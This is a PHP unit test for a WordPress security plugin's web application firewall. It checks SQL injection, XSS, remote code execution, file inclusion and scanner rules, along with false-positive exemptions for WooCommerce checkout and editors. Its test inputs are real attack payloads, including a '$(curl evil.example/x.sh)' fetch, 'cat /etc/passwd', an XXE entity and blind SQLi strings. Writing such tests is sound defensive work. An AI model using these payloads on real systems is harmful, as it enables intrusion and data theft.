<?php
/**
 * Standalone test: Phase 16 web application firewall.
 * Run: php tests/unit/waf-test.php
 */

error_reporting( E_ALL );

define( 'ABSPATH', '/tmp/' );
$_SERVER['REMOTE_ADDR'] = '203.0.113.10';

require __DIR__ . '/wp-stubs.php';
require __DIR__ . '/wp-admin-stubs.php';
require __DIR__ . '/fake-wpdb.php';
$GLOBALS['wpdb'] = new ABSS_Fake_WPDB();

$failures = 0;
function check( $label, $condition ) {
	global $failures;
	if ( $condition ) {
		echo "PASS  {$label}\n";
	} else {
		$failures++;
		echo "FAIL  {$label}\n";
	}
}

require dirname( __DIR__, 2 ) . '/ab-security-shield.php';
foreach ( $GLOBALS['abss_test_hooks']['plugins_loaded'] as $callback ) {
	$callback();
}

use ABSecurityShield\Settings;
use ABSecurityShield\Waf;
use ABSecurityShield\WeeklyReport;

Settings::ensure_defaults();
$waf = new Waf();

function waf_request( $overrides = array() ) {
	return array_merge(
		array(
			'uri'                => '/',
			'get'                => array(),
			'post'               => array(),
			'user_agent'         => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36',
			'method'             => 'GET',
			'ip'                 => '203.0.113.10',
			// Simulated web request: the tests themselves run
			// under the CLI SAPI, which is rate-limit exempt.
			'remote_addr'        => '203.0.113.10',
			'sapi'               => 'fpm-fcgi',
			'wp_cli'             => false,
			'logged_in'          => false,
			'can_manage_options' => false,
			'can_edit_posts'     => false,
			'raw_body'           => '',
			'content_type'       => '',
		),
		$overrides
	);
}

function waf_get( $value, $key = 'q' ) {
	global $waf;
	return $waf->evaluate( waf_request( array( 'get' => array( $key => $value ) ) ) );
}

// --- Registration and defaults -------------------------------------------
$priorities = array_column( $GLOBALS['abss_test_hook_priorities']['plugins_loaded'], 'priority' );
check( 'WAF inspection hooked at plugins_loaded priority 1', in_array( 1, $priorities, true ) );

// Regression: do_action( 'plugins_loaded' ) passes an empty
// string argument; inspect() must treat it as "real request".
check( 'inspect accepts plugins_loaded empty-string argument', null === $waf->inspect( '' ) );

$defaults = Settings::defaults();
check( 'WAF on by default', true === $defaults['waf_enabled'] );
check( 'WAF monitor mode by default (blocks nothing)', 'monitor' === $defaults['waf_mode'] );
check(
	'all WAF categories on by default',
	$defaults['waf_rule_sqli'] && $defaults['waf_rule_xss'] && $defaults['waf_rule_rce']
		&& $defaults['waf_rule_lfi'] && $defaults['waf_rule_scanner']
);

$clean = Settings::sanitize( array( 'waf_mode' => 'destroy-everything', 'waf_enabled' => '1', 'waf_rule_xss' => 0 ) );
check( 'invalid WAF mode falls back to monitor', 'monitor' === $clean['waf_mode'] );
check( 'WAF booleans sanitised', true === $clean['waf_enabled'] && false === $clean['waf_rule_xss'] );

// --- SQL injection rules ---------------------------------------------------
check( 'sqli union select', 'sqli_union_select' === waf_get( '1 UNION SELECT user_pass FROM wp_users' )['rule'] );
check( 'sqli union/**/select comment trick', null !== waf_get( '1 union/**/select 1,2,3' ) );
check( 'sqli tautology', null !== waf_get( "1' OR 1=1 -- " ) );
check( 'sqli quote tautology', null !== waf_get( "' or 'a'='a" ) );
check( 'sqli sleep', null !== waf_get( '1 AND SLEEP(5)' ) );
check( 'sqli information_schema', null !== waf_get( '1 union select table_name from information_schema.tables' ) );
check( 'sqli stacked query', null !== waf_get( '1; DROP TABLE wp_users' ) );
check( 'sqli double-encoded', null !== waf_get( '%2527%2520UNION%2520SELECT%25201' ) );

// --- XSS rules -------------------------------------------------------------
check( 'xss script tag', 'xss_script_tag' === waf_get( '<script>alert(1)</script>' )['rule'] );
check( 'xss javascript uri', null !== waf_get( 'javascript:alert(document.cookie)' ) );
check( 'xss event handler', null !== waf_get( '<img src=x onerror=alert(1)>' ) );
check( 'xss svg onload', null !== waf_get( '<svg onload=alert(1)>' ) );
check( 'xss entity encoded', null !== waf_get( '&#x3c;script&#x3e;alert(1)' ) );

// --- RCE rules -------------------------------------------------------------
check( 'rce eval', null !== waf_get( 'eval($_POST[x])' ) );
check( 'rce base64_decode', null !== waf_get( 'base64_decode(aGVsbG8=)' ) );
check( 'rce shell metacharacter', null !== waf_get( 'test; cat /etc/passwd' ) );
check( 'rce command substitution', null !== waf_get( '$(curl evil.example/x.sh)' ) );
check( 'rce php tag', null !== waf_get( '<?php system($_GET[c]); ?>' ) );

// --- LFI rules -------------------------------------------------------------
check( 'lfi traversal', null !== waf_get( '../../wp-config.php' ) );
check( 'lfi sensitive file', null !== waf_get( '/etc/passwd' ) );
check( 'lfi wp-config in URI', null !== $waf->evaluate( waf_request( array( 'uri' => '/wp-config.php.bak' ) ) ) );
check( 'lfi php wrapper', null !== waf_get( 'php://filter/convert.base64-encode/resource=index' ) );

// --- Scanner rules ---------------------------------------------------------
$hit = $waf->evaluate( waf_request( array( 'user_agent' => 'sqlmap/1.7.2#stable (https://sqlmap.org)' ) ) );
check( 'scanner sqlmap UA', null !== $hit && 'scanner' === $hit['category'] && 'user_agent' === $hit['source'] );
check( 'scanner nikto UA', null !== $waf->evaluate( waf_request( array( 'user_agent' => 'Mozilla/5.00 (Nikto/2.5.0)' ) ) ) );
check( 'normal browser UA clean', null === $waf->evaluate( waf_request() ) );

// --- Clean traffic passes ----------------------------------------------------
check( 'clean search union jack', null === waf_get( 'union jack t-shirt large' ) );
check( 'clean search select size', null === waf_get( 'please select a size and colour' ) );
check( 'clean comment with bold', null === waf_get( 'I love <b>bold</b> text and JavaScript frameworks' ) );
check( 'clean apostrophe name', null === waf_get( "O'Brien-Smith" ) );
check( 'clean price and punctuation', null === waf_get( 'Total: $19.99 (was $29.99); save 33%!' ) );
check( 'clean product description', null === waf_get( 'Waterproof jacket, sizes S/M/L, ships in 2-3 days' ) );

// --- False-positive safeguards ----------------------------------------------
check(
	'administrator exempt',
	null === $waf->evaluate( waf_request( array( 'logged_in' => true, 'can_manage_options' => true, 'get' => array( 'q' => '<script>alert(1)</script>' ) ) ) )
);

Settings::update( array( 'login_allowlist' => array( '203.0.113.10' ) ) );
check( 'allowlisted IP exempt', null === waf_get( '1 UNION SELECT 1' ) );
Settings::update( array( 'login_allowlist' => array() ) );

check(
	'editor Elementor save on admin-ajax exempt',
	null === $waf->evaluate( waf_request( array(
		'uri'            => '/wp-admin/admin-ajax.php',
		'method'         => 'POST',
		'logged_in'      => true,
		'can_edit_posts' => true,
		'post'      => array( 'action' => 'elementor_ajax', 'data' => '{"settings":"<script>custom code</script> eval(x)"}' ),
	) ) )
);
check(
	'logged-out admin-ajax inspected',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/wp-admin/admin-ajax.php',
		'method' => 'POST',
		'post'   => array( 'action' => 'x', 'q' => '1 UNION SELECT 1' ),
	) ) )
);
check(
	'authenticated (subscriber) REST inspected, no blanket exemption',
	null !== $waf->evaluate( waf_request( array( 'uri' => '/wp-json/wp/v2/posts?search=<script>', 'logged_in' => true ) ) )
);
check(
	'logged-out REST inspected',
	null !== $waf->evaluate( waf_request( array( 'uri' => '/wp-json/wp/v2/posts?search=1%20UNION%20SELECT%201' ) ) )
);
check(
	'WooCommerce wc-ajax checkout fields relaxed',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/?wc-ajax=checkout',
		'method' => 'POST',
		'post'   => array( 'order_comments' => '<script>gift wrap</script>' ),
	) ) )
);
check(
	'WooCommerce Store API non-checkout fields still inspected',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/wp-json/wc/store/v1/cart/add-item',
		'method' => 'POST',
		'post'   => array( 'note' => '1 UNION SELECT' ),
	) ) )
);
check(
	'WooCommerce checkout address fields pass',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/checkout/',
		'method' => 'POST',
		'post'   => array(
			'woocommerce_checkout_place_order' => '1',
			'order_comments'                   => 'Leave at door; ring bell (eval is my dog name)',
			'billing_first_name'               => "O'Brien",
		),
	) ) )
);
check(
	'password field never scanned',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/wp-login.php',
		'method' => 'POST',
		'post'   => array( 'log' => 'admin', 'pwd' => "x' UNION SELECT <script>eval(1)" ),
	) ) )
);
check(
	'exact nonce fields never scanned',
	null === $waf->evaluate( waf_request( array(
		'method' => 'POST',
		'post'   => array( '_wpnonce' => 'union select', 'woocommerce-login-nonce' => '<script>eval(1)</script>' ),
	) ) )
);

// --- Category toggles and disabled -------------------------------------------
Settings::update( array( 'waf_rule_xss' => false ) );
check( 'disabled category does not match', null === waf_get( '<script>alert(1)</script>' ) );
check( 'other categories still match', null !== waf_get( '1 UNION SELECT 1' ) );
Settings::update( array( 'waf_rule_xss' => true, 'waf_enabled' => false ) );
check( 'WAF disabled matches nothing', null === waf_get( '1 UNION SELECT 1' ) );
Settings::update( array( 'waf_enabled' => true ) );

// --- Bounds -------------------------------------------------------------------
$params = array();
for ( $i = 0; $i < 250; $i++ ) {
	$params[ 'p' . $i ] = 'clean value ' . $i;
}
$params['p249'] = '1 UNION SELECT 1';
check( 'attack in last params scanned (first+last bound)', null !== $waf->evaluate( waf_request( array( 'get' => $params ) ) ) );
$params['p249'] = 'clean';
$params['p125'] = '1 UNION SELECT 1';
check( 'attack buried in middle of >200 params not scanned (documented bound)', null === $waf->evaluate( waf_request( array( 'get' => $params ) ) ) );
check( 'attack at end of long value scanned (head+tail)', null !== waf_get( str_repeat( 'a', 9000 ) . ' UNION SELECT 1' ) );
check( 'attack buried in middle of huge value not scanned (documented bound)', null === waf_get( str_repeat( 'a', 5000 ) . ' UNION SELECT 1 ' . str_repeat( 'b', 5000 ) ) );

// --- Monitor mode: count, log once per IP+rule, allow -------------------------
$GLOBALS['abss_test_transient_store'] = array();
$GLOBALS['wpdb']->tables             = array();
delete_option( Waf::STATS_OPTION );

$attack = waf_request( array(
	'uri'    => '/search/?q=secret-payload',
	'method' => 'POST',
	'post'   => array( 'comment' => '<script>alert(1)</script>', 'pwd' => 'my-real-password' ),
) );

$hit = $waf->inspect( $attack );
check( 'monitor mode returns hit and allows', null !== $hit && 'xss_script_tag' === $hit['rule'] );
check( 'monitor stats counted', 1 === $waf->today_counts()['monitored'] && 0 === $waf->today_counts()['blocked'] );

$log_rows = $GLOBALS['wpdb']->tables['wp_abss_activity_log'] ?? array();
check( 'monitor hit logged once', 1 === count( $log_rows ) && 'waf_monitored' === $log_rows[0]->event_type );
check( 'log contains rule and path only', false !== strpos( $log_rows[0]->description, 'xss_script_tag' ) && false !== strpos( $log_rows[0]->description, '/search/' ) );
check( 'log never contains payload, query or password', false === strpos( $log_rows[0]->description, 'alert' ) && false === strpos( $log_rows[0]->description, 'secret-payload' ) && false === strpos( $log_rows[0]->description, 'my-real-password' ) );

$waf->inspect( $attack );
$log_rows = $GLOBALS['wpdb']->tables['wp_abss_activity_log'] ?? array();
check( 'repeat hit counted but log throttled', 2 === $waf->today_counts()['monitored'] && 1 === count( $log_rows ) );

$waf->inspect( waf_request( array( 'get' => array( 'q' => '1 UNION SELECT 1' ) ) ) );
$log_rows = $GLOBALS['wpdb']->tables['wp_abss_activity_log'] ?? array();
check( 'different rule logs separately', 2 === count( $log_rows ) );

// --- Block mode ----------------------------------------------------------------
Settings::update( array( 'waf_mode' => 'block' ) );
$blocked = false;
try {
	$waf->inspect( waf_request( array( 'uri' => '/x/?q=1', 'get' => array( 'q' => '../../etc/passwd' ) ) ) );
} catch ( ABSS_Test_WP_Die $e ) {
	$blocked = true;
	check( 'block message is generic, no rule details', false === strpos( $e->getMessage(), 'lfi' ) && false === strpos( $e->getMessage(), 'passwd' ) );
}
check( 'block mode dies with 403 path', $blocked );
check( 'blocked stats counted', 1 === $waf->today_counts()['blocked'] );
$log_rows   = $GLOBALS['wpdb']->tables['wp_abss_activity_log'] ?? array();
$last_event = end( $log_rows );
check( 'blocked hit logged as waf_blocked', 'waf_blocked' === $last_event->event_type );
Settings::update( array( 'waf_mode' => 'monitor' ) );

// --- Stats pruning and weekly sums ----------------------------------------------
$old_date = gmdate( 'Y-m-d', time() - ( 40 * DAY_IN_SECONDS ) );
update_option(
	Waf::STATS_OPTION,
	array(
		$old_date               => array( 'monitored' => 9, 'blocked' => 9 ),
		gmdate( 'Y-m-d' )       => array( 'monitored' => 2, 'blocked' => 1 ),
		gmdate( 'Y-m-d', time() - ( 3 * DAY_IN_SECONDS ) ) => array( 'monitored' => 3, 'blocked' => 0 ),
	),
	false
);
$waf->inspect( waf_request( array( 'get' => array( 'q' => '<script>x</script>' ) ) ) );
$stats = $waf->stats();
check( 'stats older than retention pruned', ! isset( $stats[ $old_date ] ) );
$week = $waf->counts_last_days( 7 );
check( 'weekly counts sum last 7 days', 6 === $week['monitored'] && 1 === $week['blocked'] );

// --- Weekly report includes WAF line ---------------------------------------------
$body = ( new WeeklyReport() )->build_body();
check( 'weekly report has WAF section', false !== strpos( $body, 'Web application firewall (last 7 days)' ) );
check( 'weekly report WAF counts honest', false !== strpos( $body, '6 monitored (allowed), 1 blocked' ) );


// --- N1/N3 regressions (2.0.1) ---------------------------------------------
check(
	'wc-ajax append does not bypass URI inspection',
	null !== $waf->evaluate( waf_request( array(
		'uri' => '/?wc-ajax=x&id=1%20UNION%20SELECT%20password',
		'get' => array( 'wc-ajax' => 'x', 'id' => '1 UNION SELECT password' ),
	) ) )
);
check(
	'unknown wc-ajax action body inspected',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/?wc-ajax=evil_action',
		'method' => 'POST',
		'get'    => array( 'wc-ajax' => 'evil_action' ),
		'post'   => array( 'q' => '<script>x</script>' ),
	) ) )
);
check(
	'genuine wc-ajax query string still inspected',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/?wc-ajax=checkout&id=1%20UNION%20SELECT%201',
		'method' => 'POST',
		'get'    => array( 'wc-ajax' => 'checkout', 'id' => '1 UNION SELECT 1' ),
		'post'   => array( 'order_comments' => 'gift wrap' ),
	) ) )
);
check(
	'search phrase union select not blocked (s param SQLi exempt)',
	null === $waf->evaluate( waf_request( array(
		'uri' => '/?s=union+select+tutorial',
		'get' => array( 's' => 'union select tutorial' ),
	) ) )
);
check(
	'search param still XSS inspected',
	null !== $waf->evaluate( waf_request( array(
		'uri' => '/?s=%3Cscript%3E',
		'get' => array( 's' => '<script>alert(1)</script>' ),
	) ) )
);
check(
	'non-search union select still hits',
	null !== $waf->evaluate( waf_request( array(
		'uri' => '/?q=union+select+tutorial',
		'get' => array( 'q' => 'union select tutorial' ),
	) ) )
);

// --- 2.0.2 regressions: field-level WooCommerce relief only ----------------
check(
	'add-to-cart field does not exempt other POST fields',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/product/test/',
		'method' => 'POST',
		'post'   => array( 'add-to-cart' => '123', 'q' => '1 UNION SELECT password' ),
	) ) )
);
check(
	'checkout nonce field does not exempt RCE in other field',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/anything/',
		'method' => 'POST',
		'post'   => array( 'woocommerce_checkout_place_order' => '1', 'x' => 'eval($_POST[y])' ),
	) ) )
);
check(
	'known wc-ajax action does not exempt other POST fields',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/?wc-ajax=checkout',
		'method' => 'POST',
		'get'    => array( 'wc-ajax' => 'checkout' ),
		'post'   => array( 'billing_first_name' => "O'Brien", 'evil' => '../../etc/passwd' ),
	) ) )
);
check(
	'cart path does not exempt other POST fields',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/cart/',
		'method' => 'POST',
		'post'   => array( 'woocommerce_cart_nonce' => 'abc', 'evil' => '<script>x</script>' ),
	) ) )
);
check(
	'genuine checkout with apostrophes and symbols passes',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/checkout/',
		'method' => 'POST',
		'post'   => array(
			'woocommerce_checkout_place_order' => '1',
			'billing_first_name'               => "O'Brien",
			'billing_address_1'                => "12 St. Mary's Road; Apt #4 (rear)",
			'shipping_company'                 => 'Smith & Sons; Ltd',
			'order_comments'                   => "Please knock; don't ring -- baby sleeping (gift)",
		),
	) ) )
);
check(
	'RCE inside relaxed checkout field still caught',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/checkout/',
		'method' => 'POST',
		'post'   => array( 'billing_first_name' => 'eval($_POST[x])' ),
	) ) )
);
check(
	'substring wp-json/wc path earns no relief',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/anything/wp-json/wc/store/v1/items',
		'method' => 'POST',
		'post'   => array( 'billing_first_name' => "x' UNION SELECT password -- " ),
	) ) )
);
check(
	'anchored Store API route gets field relief',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/wp-json/wc/store/v1/checkout',
		'method' => 'POST',
		'post'   => array( 'billing_first_name' => "O'Brien", 'order_comments' => "don't ring; knock" ),
	) ) )
);
check(
	'rest_route WooCommerce route gets field relief',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/?rest_route=/wc/store/v1/checkout',
		'method' => 'POST',
		'get'    => array( 'rest_route' => '/wc/store/v1/checkout' ),
		'post'   => array( 'billing_first_name' => "O'Brien" ),
	) ) )
);
check(
	'rest_route attack in other field caught',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/?rest_route=/wc/store/v1/checkout',
		'method' => 'POST',
		'get'    => array( 'rest_route' => '/wc/store/v1/checkout' ),
		'post'   => array( 'evil' => '1 UNION SELECT password' ),
	) ) )
);
// 2.3.7: forged ?rest_route= on non-REST endpoints earns
// no REST treatment and no central-agent exemption.
foreach ( array( '/wp-admin/admin-ajax.php', '/wp-login.php', '/xmlrpc.php', '/some/page/' ) as $forged_path ) {
	check(
		"forged rest_route on {$forged_path} does not bypass WAF",
		null !== $waf->evaluate( waf_request( array(
			'uri'    => $forged_path . '?rest_route=/abss/v1/agent/settings/push',
			'method' => 'POST',
			'get'    => array( 'rest_route' => '/abss/v1/agent/settings/push' ),
			'post'   => array( 'evil' => '1 UNION SELECT password' ),
		) ) )
	);
}
check(
	'forged rest_route Woo route on admin-ajax gets no field relief',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/wp-admin/admin-ajax.php?rest_route=/wc/store/v1/checkout',
		'method' => 'POST',
		'get'    => array( 'rest_route' => '/wc/store/v1/checkout' ),
		'post'   => array( 'billing_first_name' => "x' UNION SELECT password -- " ),
	) ) )
);
check(
	'genuine plain-permalink agent route still exempt (HMAC is the protection)',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/?rest_route=/abss/v1/agent/settings/push',
		'method' => 'POST',
		'get'    => array( 'rest_route' => '/abss/v1/agent/settings/push' ),
		'post'   => array( 'settings' => 'waf rule pattern UNION SELECT' ),
	) ) )
);
check(
	'genuine index.php rest_route still REST',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/index.php?rest_route=/wc/store/v1/checkout',
		'method' => 'POST',
		'get'    => array( 'rest_route' => '/wc/store/v1/checkout' ),
		'post'   => array( 'billing_first_name' => "O'Brien" ),
	) ) )
);
check(
	'normal admin-ajax action passes',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/wp-admin/admin-ajax.php',
		'method' => 'POST',
		'post'   => array( 'action' => 'heartbeat', 'data' => 'screen' ),
	) ) )
);
check(
	'POST field named s gets no search exemption',
	null !== $waf->evaluate( waf_request( array(
		'uri'    => '/',
		'method' => 'POST',
		'post'   => array( 's' => 'union select tutorial' ),
	) ) )
);
check(
	'admin GET search gets no search exemption',
	null !== $waf->evaluate( waf_request( array(
		'uri' => '/wp-admin/edit.php?s=union+select+tutorial',
		'get' => array( 's' => 'union select tutorial' ),
	) ) )
);

// 2.1.1: sensitive-field skip is exact-name only.
foreach ( array( 'author', 'auth_token_evil', 'passage', 'tokenize', 'secret_note', 'api_key_evil' ) as $field ) {
	check(
		"field {$field} is inspected",
		null !== $waf->evaluate( waf_request( array(
			'uri'    => '/wp-comments-post.php',
			'method' => 'POST',
			'post'   => array( $field => '<script>alert(1)</script>' ),
		) ) )
	);
}
check(
	'real password field still never scanned',
	null === $waf->evaluate( waf_request( array(
		'uri'    => '/wp-login.php',
		'method' => 'POST',
		'post'   => array( 'log' => 'admin', 'pwd' => "P@ss' UNION SELECT <script>" ),
	) ) )
);

// --- Batch A (2.2.0): JSON/XML bodies, auth scope, rules, context -------
function waf_body( $body, $content_type, $overrides = array() ) {
	global $waf;
	return $waf->evaluate( waf_request( array_merge(
		array(
			'uri'          => '/wp-json/wp/v2/posts',
			'method'       => 'POST',
			'raw_body'     => $body,
			'content_type' => $content_type,
		),
		$overrides
	) ) );
}

// JSON body inspection (REST / Store API shapes).
check( 'JSON script title hit', null !== waf_body( '{"title":"<script>alert(1)</script>"}', 'application/json' ) );
check( 'JSON union select hit', null !== waf_body( '{"search":"1 UNION SELECT password"}', 'application/json' ) );
check( 'JSON clean body passes', null === waf_body( '{"title":"Hello world","content":"A nice post about unions and selection"}', 'application/json' ) );
check( 'JSON sensitive password field skipped', null === waf_body( '{"username":"admin","password":"x UNION SELECT <script>eval(1)"}', 'application/json' ) );
check( 'JSON nested sensitive field skipped, sibling inspected', null !== waf_body( '{"a":{"password":"clean"},"b":"<script>x</script>"}', 'application/json' ) );
check( 'JSON unicode escape decoded', null !== waf_body( '{"q":"\u003cscript\u003ealert(1)"}', 'application/json' ) );
check( 'malformed JSON raw fallback hit', null !== waf_body( '{"q": <script>alert(1)', 'application/json' ) );
check( 'malformed JSON password assignment stripped', null === waf_body( '{"password":"UNION SELECT <script>","q":"hello"', 'application/json' ) );
check( 'PUT JSON inspected', null !== waf_body( '{"title":"<script>x</script>"}', 'application/json', array( 'method' => 'PUT' ) ) );
check( 'PATCH JSON inspected', null !== waf_body( '{"title":"1 UNION SELECT 1"}', 'application/json', array( 'method' => 'PATCH' ) ) );
check( 'DELETE JSON inspected', null !== waf_body( '{"q":"../../etc/passwd"}', 'application/json', array( 'method' => 'DELETE' ) ) );
check(
	'Store API checkout JSON: billing company Smith; Cat Supplies passes',
	null === waf_body(
		'{"billing_address":{"first_name":"Jo","company":"Smith; Cat Supplies","address_1":"12 St Mary Road"},"customer_note":"Leave; cat-friendly building"}',
		'application/json',
		array( 'uri' => '/wp-json/wc/store/v1/checkout' )
	)
);
check(
	'Store API JSON non-checkout field attack hit',
	null !== waf_body(
		'{"billing_address":{"company":"Smith"},"evil":"1 UNION SELECT password"}',
		'application/json',
		array( 'uri' => '/wp-json/wc/store/v1/checkout' )
	)
);
check(
	'Store API JSON RCE in billing field still hit',
	null !== waf_body(
		'{"billing_address":{"company":"eval($_POST[x])"}}',
		'application/json',
		array( 'uri' => '/wp-json/wc/store/v1/checkout' )
	)
);

// XML body inspection (XML-RPC shape), no parser / no XXE.
$xmlrpc = '<?xml version="1.0"?><methodCall><methodName>wp.getPosts</methodName><params><param><value><string>1 UNION SELECT password</string></value></param></params></methodCall>';
check( 'XML-RPC payload hit', null !== waf_body( $xmlrpc, 'text/xml', array( 'uri' => '/xmlrpc.php' ) ) );
$xmlrpc_pw = '<?xml version="1.0"?><methodCall><methodName>wp.getPosts</methodName><params><param><value><struct><member><name>password</name><value><string>UNION SELECT &lt;script&gt;</string></value></member><member><name>username</name><value><string>admin</string></value></member></struct></value></param></params></methodCall>';
check( 'XML-RPC password member skipped', null === waf_body( $xmlrpc_pw, 'text/xml', array( 'uri' => '/xmlrpc.php' ) ) );
$xxe = '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>';
check( 'XXE doctype payload hit via text extraction', null !== waf_body( $xxe, 'application/xml', array( 'uri' => '/xmlrpc.php' ) ) );
check( 'clean XML passes', null === waf_body( '<note><to>Jo</to><body>Meeting at 5; bring cat photos</body></note>', 'application/xml' ) );
check( 'XML CDATA payload hit', null !== waf_body( '<x><![CDATA[<script>alert(1)</script>]]></x>', 'text/xml' ) );
check( 'XML attribute payload hit', null !== waf_body( '<x href="javascript:alert(1)">y</x>', 'text/xml' ) );

// Authenticated scope: subscriber/editor attack blocked, Gutenberg passes.
check(
	'subscriber REST JSON attack hit',
	null !== waf_body( '{"title":"<script>alert(1)</script>"}', 'application/json', array( 'logged_in' => true ) )
);
check(
	'editor REST non-content attack hit',
	null !== waf_body( '{"meta":{"evil":"1 UNION SELECT password"}}', 'application/json', array( 'logged_in' => true, 'can_edit_posts' => true ) )
);
check(
	'editor Gutenberg code block with script-like text passes',
	null === waf_body(
		'{"title":"How script tags work","content":"<!-- wp:code --><pre><code>&lt;script&gt;alert(1)&lt;/script&gt; eval(x) union select</code></pre><!-- /wp:code -->","status":"draft"}',
		'application/json',
		array( 'logged_in' => true, 'can_edit_posts' => true )
	)
);
check(
	'subscriber same content field attack hit (no edit capability)',
	null !== waf_body(
		'{"content":"<script>alert(1)</script>"}',
		'application/json',
		array( 'logged_in' => true )
	)
);
check(
	'subscriber elementor action on front page inspected',
	null !== $waf->evaluate( waf_request( array(
		'uri'       => '/',
		'method'    => 'POST',
		'logged_in' => true,
		'post'      => array( 'action' => 'elementor_evil', 'q' => '1 UNION SELECT 1' ),
	) ) )
);
check(
	'subscriber elementor action on admin-ajax inspected (no edit cap)',
	null !== $waf->evaluate( waf_request( array(
		'uri'       => '/wp-admin/admin-ajax.php',
		'method'    => 'POST',
		'logged_in' => true,
		'post'      => array( 'action' => 'elementor_ajax', 'q' => '1 UNION SELECT 1' ),
	) ) )
);
check(
	'editor elementor action off admin-ajax inspected',
	null !== $waf->evaluate( waf_request( array(
		'uri'            => '/',
		'method'         => 'POST',
		'logged_in'      => true,
		'can_edit_posts' => true,
		'post'           => array( 'action' => 'elementor_ajax', 'q' => '1 UNION SELECT 1' ),
	) ) )
);
check(
	'logged-in admin-ajax non-elementor inspected',
	null !== $waf->evaluate( waf_request( array(
		'uri'       => '/wp-admin/admin-ajax.php',
		'method'    => 'POST',
		'logged_in' => true,
		'post'      => array( 'action' => 'some_plugin', 'q' => '<script>x</script>' ),
	) ) )
);

// Administrator inspection setting.
check( 'waf_inspect_admins off by default', false === Settings::defaults()['waf_inspect_admins'] );
Settings::update( array( 'waf_inspect_admins' => true ) );
check(
	'admin inspected when waf_inspect_admins on',
	null !== $waf->evaluate( waf_request( array(
		'logged_in'          => true,
		'can_manage_options' => true,
		'can_edit_posts'     => true,
		'get'                => array( 'q' => '<script>alert(1)</script>' ),
	) ) )
);
check(
	'admin Gutenberg content relief still applies when inspected',
	null === waf_body(
		'{"content":"<!-- wp:code --><pre><script>alert(1)</script></pre>","status":"draft"}',
		'application/json',
		array( 'logged_in' => true, 'can_manage_options' => true, 'can_edit_posts' => true )
	)
);
Settings::update( array( 'waf_inspect_admins' => false ) );
check(
	'admin exempt again when setting off',
	null === $waf->evaluate( waf_request( array(
		'logged_in'          => true,
		'can_manage_options' => true,
		'get'                => array( 'q' => '<script>alert(1)</script>' ),
	) ) )
);

// Rule variants (audit B3-B6).
check( 'union/*x*/select hit', null !== waf_get( '1 union/*x*/select 1' ) );
check( 'mysql conditional comment union hit', null !== waf_get( '1 /*!50000UNION*/ /*!50000SELECT*/ 1' ) );
check( 'union distinct select hit', null !== waf_get( '1 union distinct select 1' ) );
check( 'union(select hit', null !== waf_get( '1 UNION(SELECT 1)' ) );
check( 'or 1 like 1 hit', null !== waf_get( '1 or 1 like 1' ) );
check( 'or 1<2 hit', null !== waf_get( "' or 1<2 -- " ) );
check( 'or true hit', null !== waf_get( "' or true-- -" ) );
check( 'char tautology hit', null !== waf_get( "' or char(97)=char(97)-- -" ) );
check( 'hex tautology hit', null !== waf_get( "' or 0x61=0x61-- -" ) );
check( 'blind subquery hit', null !== waf_get( "' and (select substr(password,1,1) from wp_users)=char(36)-- -" ) );
check( 'concat sqli hit', null !== waf_get( "1 union select concat(user_login,0x3a) from wp_users" ) );
check( 'svg/onload hit', null !== waf_get( '<svg/onload=alert(1)>' ) );
check( 'details/open/ontoggle hit', null !== waf_get( '<details/open/ontoggle=alert(1)>' ) );
check( "tab in javascript: hit", null !== waf_get( "<a href=\"java\tscript:alert(1)\">x</a>" ) );
check( 'semicolon-less entity script hit', null !== waf_get( '&#60script&#62alert(1)' ) );
check( 'entity slash svg onload hit', null !== waf_get( '<svg&#47;onload=alert(1)>' ) );
check( 'system($_GET[c]) hit', null !== waf_get( 'system($_GET[c])' ) );
check( 'exec($_GET[c]) hit', null !== waf_get( 'exec($_GET[c])' ) );
check( 'include var hit', null !== waf_get( 'include($_GET[f])' ) );
check( 'unserialize hit', null !== waf_get( 'unserialize($_COOKIE[x])' ) );
check( 'call_user_func hit', null !== waf_get( 'call_user_func($_GET[f],1)' ) );
check( 'file_put_contents php hit', null !== waf_get( 'file_put_contents("x.php",$_POST[c])' ) );
check( 'short echo tag hit', null !== waf_get( '<?=system($_GET[c])?>' ) );
check( 'shell path id hit', null !== waf_get( 'x && /usr/bin/id' ) );
check( 'shell php -r hit', null !== waf_get( 'x;php -r evil' ) );
check( 'shell python hit', null !== waf_get( 'x;python3 -c evil' ) );
check( '/etc/./passwd hit', null !== waf_get( '/etc/./passwd' ) );
check( '.env path hit', null !== waf_get( '../.env' ) );
check( '/.env uri hit', null !== $waf->evaluate( waf_request( array( 'uri' => '/.env' ) ) ) );
check( '.git/config hit', null !== waf_get( '/.git/config' ) );
check( '.htaccess traversal hit', null !== waf_get( '../.htaccess' ) );
check( 'web.config hit', null !== waf_get( '../web.config' ) );
check( 'compress.zlib wrapper hit', null !== waf_get( 'compress.zlib://evil' ) );
check( 'ssh2 wrapper hit', null !== waf_get( 'ssh2.shell://evil' ) );

// False-positive corpus.
check( 'checkout company Smith; Cat Supplies passes in genuine context', null === $waf->evaluate( waf_request( array(
	'uri'    => '/?wc-ajax=checkout',
	'method' => 'POST',
	'get'    => array( 'wc-ajax' => 'checkout' ),
	'post'   => array( 'billing_company' => 'Smith; Cat Supplies', 'order_comments' => 'Please leave; cat-friendly building' ),
) ) ) );
